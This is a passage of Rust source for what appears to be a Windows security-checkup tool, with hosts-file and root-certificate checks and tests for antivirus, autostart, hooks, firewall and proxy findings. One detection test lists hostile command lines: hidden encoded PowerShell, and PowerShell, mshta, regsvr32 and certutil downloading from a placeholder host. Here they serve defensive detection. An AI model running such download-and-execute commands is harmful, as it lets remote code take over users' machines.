            "This PC is kept away from sites that protect it",
            "The hosts file sends them nowhere. Malware does that so it is not found. Some tools \
             against telemetry do it too.",
        );
        for (address, name) in blocked.iter().take(10) {
            out = out.evidence(name, format!("Sent to {address}"));
        }
        let file = format!(r"{}\System32\drivers\etc\hosts", windows_folder());
        return found(
            out.step(
                "Remove these lines from the hosts file, with Notepad started as administrator.",
            )
            .step("Then start a full scan.")
            .fix(Fix::show(file))
            .fix(Fix::Do(Action::FullScan)),
        );
    }
    let elsewhere: Vec<&str> = lines
        .iter()
        .filter(|(address, _)| {
            address.parse::<IpAddr>().is_ok_and(|ip| !ip.is_loopback() && !ip.is_unspecified())
        })
        .map(|(_, name)| name.as_str())
        .collect();
    fine(match (lines.len(), elsewhere.len()) {
        (0, _) => "None".into(),
        (n, 0) => format!("{} blocked in the hosts file", plural(n, "name is", "names are")),
        (_, _) => {
            format!("Only those somebody entered in the hosts file: {}", join_some(&elsewhere, 4))
        }
    })
}

fn certificates(f: &Facts) -> Judged {
    let added = known(&f.roots)?;
    if added.is_empty() || f.machine.managed {
        return fine(match added.len() {
            0 => "None".to_owned(),
            n => format!("{n}, set by your company or school"),
        });
    }
    let mut out = Finding::new(
        "certificates",
        AREA,
        Severity::Tip,
        format!(
            "This PC trusts {} that did not come with Windows",
            plural(added.len(), "certificate authority", "certificate authorities")
        ),
        "Whoever holds one can read encrypted connections of this PC. Antivirus programs, VPNs and \
         tools for developers add their own.",
    );
    for name in added.iter().take(12) {
        out = out.evidence("Trusted", name);
    }
    found(
        out.step(
            "If you know where they are from, ignore this. If not, search the web for their names.",
        )
        .step("To remove one, open the certificates and look under Trusted Root Certification Authorities.")
        .fix(Fix::Open(Page::Tool(Tool::Certificates))),
    )
}

#[cfg(test)]
mod tests {
    use super::super::testing::*;
    use super::*;
    use crate::model::facts::testing::*;
    use crate::sys::autostart::Entry;
    use crate::sys::hooks::Hook;
    use crate::sys::load::Process;
    use crate::sys::security::{Antivirus, Firewall, Threat};
    use crate::sys::services::Service;

    #[test]
    fn without_an_antivirus() {
        let mut f = healthy();
        f.antivirus = Ok(vec![Antivirus { name: "Trial AV".into(), on: false, up_to_date: true }]);
        f.defender.as_mut().unwrap().enabled = false;
        assert_eq!(one(&f, "antivirus").severity, Severity::Critical);
        // Another one is on, and Windows' own has stepped back.
        f.antivirus = Ok(vec![Antivirus { name: "Other AV".into(), on: true, up_to_date: true }]);
        f.defender.as_mut().unwrap().mode = "Passive Mode".into();
        assert_eq!(nothing(&f, "antivirus"), "Other AV is on and up to date");
    }

    #[test]
    fn third_party_signatures_are_not_updated_by_defender() {
        let mut f = healthy();
        f.antivirus = Ok(vec![Antivirus { name: "Other AV".into(), on: true, up_to_date: false }]);
        f.defender.as_mut().unwrap().mode = "Passive Mode".into();
        let found = one(&f, "antivirus");
        assert_eq!(found.id, "signatures");
        assert!(!found.fixes.contains(&Fix::Do(Action::UpdateSignatures)));
        assert!(found.steps[0].contains("Other AV"));
    }

    #[test]
    fn an_antivirus_that_sleeps_or_is_old() {
        let mut f = healthy();
        f.defender.as_mut().unwrap().real_time = false;
        assert_eq!(one(&f, "antivirus").id, "real-time");
        let mut f = healthy();
        f.defender.as_mut().unwrap().signatures_age = 9;
        let found = one(&f, "antivirus");
        assert_eq!((found.id.as_str(), found.severity), ("signatures", Severity::Serious));
        assert_eq!(found.evidence[1].value, "From 9 days ago");
        assert!(found.fixes.contains(&Fix::Do(Action::UpdateSignatures)));
        let mut f = healthy();
        f.defender.as_mut().unwrap().quick_scan_age = None;
        assert_eq!(one(&f, "antivirus").severity, Severity::Tip);
    }

    #[test]
    fn threats_that_are_there_and_that_are_gone() {
        let threat = |active, days| Threat {
            name: "Trojan:X".into(),
            active,
            at: ago(days),
            place: String::new(),
        };
        let mut f = healthy();
        f.threats = Ok(vec![threat(true, 1), threat(false, 2)]);
        assert_eq!(one(&f, "threats").severity, Severity::Critical);
        f.threats = Ok(vec![threat(false, 2)]);
        assert_eq!(one(&f, "threats").severity, Severity::Tip);
        f.threats = Ok(vec![threat(false, 90)]);
        nothing(&f, "threats");
    }

    #[test]
    fn exclusions_that_are_too_wide() {
        for wide in [
            r"C:\",
            ".exe",
            r"C:\Users\me\AppData",
            r"C:\Users\me\AppData\Local\Temp\",
            "powershell.exe",
        ] {
            assert!(is_wide(wide), "{wide}");
        }
        for narrow in [r"G:\code", r"C:\Program Files\Steam", ".iso", "node.exe"] {
            assert!(!is_wide(narrow), "{narrow}");
        }
        let mut f = healthy();
        f.exclusions = Ok(vec![r"G:\code".into()]);
        nothing(&f, "exclusions");
        f.exclusions = Ok(vec![r"C:\".into()]);
        assert_eq!(one(&f, "exclusions").severity, Severity::Serious);
    }

    fn starting(command: &str, path: &str, file: Option<crate::model::facts::File>) -> Facts {
        let mut f = healthy();
        if let Some(file) = file {
            f.files.0.insert(path.to_lowercase(), file);
        }
        f.autostart.as_mut().unwrap().push(Entry {
            name: "Thing".into(),
            command: command.into(),
            exe: Some(path.into()),
            source: Source::RunUser,
            id: "Thing".into(),
            enabled: true,
            at_start: true,
            ..Entry::default()
        });
        f
    }

    #[test]
    fn one_odd_thing_alone_is_no_reason() {
        // Small tools are often not signed.
        let tool = r"C:\Tools\tiny\tiny.exe";
        let text = nothing(&starting(tool, tool, Some(unsigned())), "autostart");
        assert!(text.contains("Not signed, which is common for small tools: Thing"), "{text}");
        // Signed programs may sit where they like.
        let odd = r"C:\Users\me\Downloads\portable.exe";
        nothing(&starting(odd, odd, Some(signed("Contoso"))), "autostart");
        // Script hosts are everyday tools, too.
        let script = r"C:\Windows\System32\wscript.exe";
        nothing(
            &starting(
                r#"wscript.exe "C:\Program Files\A\start.vbs""#,
                script,
                Some(signed("Microsoft Windows")),
            ),
            "autostart",
        );
        let shell = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        nothing(
            &starting(
                r"powershell.exe -WindowStyle Hidden -File C:\Tools\sync.ps1",
                shell,
                Some(signed("Microsoft Windows")),
            ),
            "autostart",
        );
    }

    #[test]
    fn several_odd_things_are() {
        let temp = r"C:\Users\me\AppData\Local\Temp\a.exe";
        let found = one(&starting(temp, temp, Some(unsigned())), "autostart");
        assert_eq!(found.severity, Severity::Warning);
        assert_eq!(found.clues.len(), 2);
        assert!(matches!(
            found.fixes.last(),
            Some(Fix::Do(Action::Startup { enabled: false, .. }))
        ));

        let fake = r"C:\Users\me\AppData\Roaming\svchost.exe";
        let found = one(&starting(fake, fake, Some(unsigned())), "autostart");
        assert_eq!(found.severity, Severity::Serious);
        assert!(found.clues[0].contains("name of a part of Windows"));
    }

    #[test]
    fn commands_that_hide_what_they_do() {
        for alarming in [
            "powershell -w hidden -enc SQBFAFgA",
            "powershell.exe IEX (New-Object Net.WebClient).DownloadString('http://x.y/a')",
            "mshta http://x.y/a.hta",
            "regsvr32 /s /i:https://x.y/a.sct scrobj.dll",
            "certutil -urlcache -f http://x.y a.exe",
        ] {
            assert!(
                odd_command(alarming).is_some_and(|(points, _)| points >= ALARMING),
                "{alarming}"
            );
        }
        for usual in [
            "powershell -NoProfile -File C:\\Tools\\a.ps1",
            "rundll32.exe shell32.dll,Control_RunDLL",
            "cmd /c start notepad",
            "",
        ] {
            assert_eq!(odd_command(usual), None, "{usual}");
        }
        assert!(two_endings(r"C:\invoice.pdf.exe") && !two_endings(r"C:\setup.1.2.exe"));
    }

    #[test]
    fn services_are_looked_at_too() {
        let mut f = healthy();
        let path = r"C:\Users\Public\svc.exe";
        f.files.0.insert(path.to_lowercase(), unsigned());
        f.services.as_mut().unwrap().push(Service {
            name: "svc".into(),
            display: "Helper".into(),
            command: path.into(),
            ..Service::default()
        });
        assert!(one(&f, "autostart").title.starts_with("Helper starts by itself"));
    }

    #[test]
    fn hooks_by_their_danger() {
        let hook = |kind, target: &str| Hook {
            kind,
            target: target.into(),
            value: "x.exe".into(),
            place: format!("HKLM {target}"),
        };
        let mut f = healthy();
        f.hooks = vec![hook(Kind::Debugger, "taskmgr.exe")];
        assert!(nothing(&f, "hooks").contains("instead of Task Manager"));
        f.hooks = vec![hook(Kind::Debugger, "sethc.exe")];
        assert_eq!(one(&f, "hooks").severity, Severity::Critical);
        f.hooks = vec![hook(Kind::Debugger, "notepad.exe")];
        assert_eq!(one(&f, "hooks").severity, Severity::Warning);
        f.hooks.clear();
        f.wmi_hooks = Ok(vec![hook(Kind::Wmi, "")]);
        assert_eq!(one(&f, "hooks").severity, Severity::Serious);
    }

    #[test]
    fn a_program_that_pretends_to_be_windows() {
        let mut f = healthy();
        let list = &mut f.load.as_mut().unwrap().processes;
        // Without administrator rights some paths are not known. That is no accusation.
        list.push(Process { name: "csrss.exe".into(), path: None, ..Process::default() });
        nothing(&f, "processes");
        let list = &mut f.load.as_mut().unwrap().processes;
        list.push(Process {
            name: "lsass.exe".into(),
            path: Some(r"C:\ProgramData\lsass.exe".into()),
            ..Process::default()
        });
        assert_eq!(one(&f, "processes").severity, Severity::Critical);
    }

    #[test]
    fn firewalls() {
        let mut f = healthy();
        f.firewall = Ok(Firewall { domain: false, private: true, public: true, off_here: false });
        let found = one(&f, "firewall");
        assert_eq!(found.fixes, [security("network")], "let Windows manage individual profiles");
        assert_eq!(
            (found.severity, found.title.as_str()),
            (Severity::Warning, "The firewall is off for company networks")
        );
        f.firewall = Ok(Firewall { domain: true, private: false, public: false, off_here: true });
        assert_eq!(one(&f, "firewall").severity, Severity::Serious);
        f.other_firewalls =
            Ok(vec![Antivirus { name: "Other".into(), on: true, up_to_date: true }]);
        assert_eq!(nothing(&f, "firewall"), "Other is on");
    }

    #[test]
    fn secure_boot_and_its_certificates() {
        let mut f = healthy();
        f.secure_boot.certificates = Some("NotStarted".into());
        assert_eq!(one(&f, "secure-boot").id, "boot-certificates");
        f.secure_boot.on = Some(false);
        assert_eq!(one(&f, "secure-boot").severity, Severity::Tip);
        f.secure_boot.on = None;
        nothing(&f, "secure-boot");
    }

    #[test]
    fn encryption_matters_more_on_a_laptop() {
        let mut f = healthy();
        f.encryption = Ok(Encryption::Off);
        assert_eq!(one(&f, "encryption").severity, Severity::Tip);
        f.machine.laptop = true;
        assert_eq!(one(&f, "encryption").severity, Severity::Warning);
    }

    #[test]
    fn a_proxy_that_is_gone_breaks_the_web() {
        let mut f = healthy();
        let p = &mut f.net.as_mut().unwrap().proxy;
        (p.on, p.server) = (true, "http=127.0.0.1:8080;https=127.0.0.1:8080".into());
        assert_eq!(one(&f, "proxy").severity, Severity::Serious);
        f.conns = vec![listening(8080)];
        assert_eq!(one(&f, "proxy").severity, Severity::Tip);
        f.machine.managed = true;
        nothing(&f, "proxy");
    }

    fn listening(port: u16) -> crate::sys::conns::Conn {
        use crate::sys::conns::{Conn, Proto, TcpState};
        Conn {
            proto: Proto::Tcp,
            local: ([127, 0, 0, 1], port).into(),
            remote: None,
            state: Some(TcpState::Listening),
            pid: 1,
            created: 0,
        }
    }

    #[test]
    fn the_hosts_file() {
        let mut f = healthy();
        let lines =
            |list: &[(&str, &str)]| list.iter().map(|(a, n)| ((*a).into(), (*n).into())).collect();
        f.net.as_mut().unwrap().hosts = lines(&[("0.0.0.0", "ads.example.com")]);
        assert_eq!(nothing(&f, "hosts"), "1 name is blocked in the hosts file");
        f.net.as_mut().unwrap().hosts = lines(&[("192.168.0.9", "nas.home")]);
        assert!(nothing(&f, "hosts").contains("nas.home"));
        f.net.as_mut().unwrap().hosts = lines(&[("127.0.0.1", "download.windowsupdate.com")]);
        assert_eq!(one(&f, "hosts").severity, Severity::Serious);
    }

    #[test]
    fn doors_that_stand_open() {
        let set = |edit: fn(&mut Facts)| {
            let mut f = healthy();
            edit(&mut f);
            f
        };
        assert_eq!(one(&set(|f| f.doors.uac = false), "uac").severity, Severity::Serious);
        assert_eq!(one(&set(|f| f.doors.silent_admin = true), "uac").severity, Severity::Warning);
        assert_eq!(
            one(&set(|f| f.doors.smart_screen = false), "smart-screen").severity,
            Severity::Warning
        );
        assert_eq!(
            one(&set(|f| f.doors.remote_desktop = true), "remote-desktop").severity,
            Severity::Tip
        );
        assert_eq!(
            one(&set(|f| f.doors.old_file_sharing = true), "file-sharing").severity,
            Severity::Serious
        );
        assert_eq!(
            one(&set(|f| f.doors.password_in_registry = true), "sign-in").severity,
            Severity::Warning
        );
        assert_eq!(
            one(&set(|f| f.memory_integrity = Ok(false)), "memory-integrity").severity,
            Severity::Tip
        );
        assert_eq!(one(&set(|f| f.tpm = None), "tpm").severity, Severity::Tip);
        assert_eq!(
            one(&set(|f| f.roots = Ok(vec!["Odd CA".into()])), "certificates").severity,
            Severity::Tip
        );
        let forced = set(|f| f.doors.forced_extensions = vec![("Chrome".into(), "abc".into())]);
        assert_eq!(
            one(&forced, "extensions").title,
            "An extension was put into your browser by force"
        );
        let mut exposed = set(|f| f.doors.remote_desktop = true);
        exposed.doors.remote_desktop_secure = false;
        assert_eq!(one(&exposed, "remote-desktop").severity, Severity::Serious);
    }

    #[test]
    fn programs_for_remote_control() {
        let mut f = healthy();
        f.programs[0].name = "AnyDesk".into();
        let found = one(&f, "remote-control");
        assert_eq!(
            (found.severity, found.title.as_str()),
            (Severity::Tip, "AnyDesk can let somebody else use this PC")
        );
        f.services.as_mut().unwrap()[0].display = "TeamViewer 15".into();
        assert_eq!(one(&f, "remote-control").severity, Severity::Warning);
    }

    #[test]
    fn places_where_programs_do_not_belong() {
        for odd in [
            r"C:\Users\me\AppData\Local\Temp\x\a.exe",
            r"C:\Users\me\AppData\Roaming\a.exe",
            r"C:\ProgramData\a.exe",
            r"C:\Users\Public\Libraries\a.exe",
        ] {
            assert!(is_odd_place(odd), "{odd}");
        }
        for usual in [
            r"C:\Users\me\AppData\Roaming\Spotify\Spotify.exe",
            r"C:\Users\me\AppData\Local\Programs\x\a.exe",
            r"C:\ProgramData\Vendor\a.exe",
            r"C:\Program Files\a\a.exe",
            "",
        ] {
            assert!(!is_odd_place(usual), "{usual}");
        }
    }
}
